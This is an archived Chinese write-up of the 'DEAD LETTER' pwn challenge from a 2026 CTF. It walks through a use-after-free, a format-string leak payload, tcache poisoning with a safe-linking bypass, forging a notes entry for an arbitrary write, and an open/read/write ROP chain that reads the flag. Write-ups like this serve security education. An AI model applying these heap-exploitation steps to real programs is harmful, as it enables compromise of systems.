> **赛事**：2026 第八届“金盾信安杯”网络与数据安全大赛 · Pwn
> **来源**：线上公开 WriteUp（@Shen）· <https://mp.weixin.qq.com/s/KQtdEbSYcKICrlyq_ak9ew>
> **归档说明**：按题目拆分排版，仅调整标题层级并移除外链图片；原文 flag 已脱敏，保持 `flag{已脱敏}` 原样。

# DEAD LETTER

保护与程序行为

目标是 glibc 2.35 的 x86-64 PIE，开启 Full RELRO、Canary、NX 与 seccomp。syscall 白名单只允许少量文件操作，因此不能直接执行 shell，最终目标是构造 `openat/read/write` 的 ORW 链。

程序提供笔记菜单，与漏洞相关的操作是：

```
archive
compact
reopen
memo
revise
reserve
```

UAF 的形成

`compact` 会释放旧数据块，但 `reopen` 又把原指针重新设置为可访问状态，同时把 size 改成新的长度。这会产生一个既已经进入分配器空闲链表、又能通过菜单读写的 chunk。

```
archive(i)
compact(i, new_size)  # 原块被 free
reopen(i)             # ptr 指回已释放块，size 变成 new_size
```

由于 size 可以单独改变，后续 `revise` 能越过原 allocation 的边界。
DEAD LETTER 的堆利用链

格式化字符串泄漏

`memo` 使用 note 内容作为格式串。在精心排布的堆栈格式下，一次格式化可以同时泄漏多个值：

```
%9$p|%11$p|%12$p|%15$p|%21$p
```

分别得到：

```
堆地址
key
rand
main.rbp
libc 返回地址
```

程序中的 PIE 基址没有直接泄漏，而是通过 key 与 rand 的旋转关系恢复：

```
pie  = rol64(key, 17) ^ rand - 0x13f7
libc = leaked_ret - 0x29d90
```

伪造 notes 表

目标是在 notes 数组附近伪造一个条目，使 `revise(0)` 变成任意地址写。利用步骤如下：
- 创建两个 0x50 tcache chunk；
- compact 时把新尺寸设为 0x30，避免后续 reserve 的 malloc 抢走 tcache；
- 用 UAF 写 tcache head 的 fd；
- safe-linking 编码为 `target ^ (heap >> 12)`；
- 第二次 malloc 落到 `pie+0x5040`；
- 在该位置写入伪造条目。

关键伪代码：

```
for i in (1, 2):
    archive(i)
    compact(i, 0x30)

reopen(1)
reopen(2)
revise(2, p64((pie + 0x5040) ^ (heap >> 12)))
reserve(3, 0x40, filler)
reserve(4, 0x40, fake_note)
```

`fake_note` 的内容包括：

```
ptr   = main_rbp + 8
size  = 0x300
inuse = 1
```

于是 `revise(0)` 能直接改写 main 的返回地址。

ORW ROP

seccomp 不允许执行 shell，只能按下列顺序调用：

```
close(3)
openat(AT_FDCWD, "/flag", O_RDONLY)
openat(AT_FDCWD, "flag", O_RDONLY)   # 兜底
read(3, buf, 0x100)
write(1, buf, 0x100)
```

必须先 `close(3)`，再打开 Flag。如果先打开 Flag 再关闭 fd 3，就会把刚获得的文件描述符直接关掉。

退出菜单触发 main 返回后，ROP 链开始执行并把内容写到 stdout。

脱敏 Flag：

```
flag{已脱敏}
```
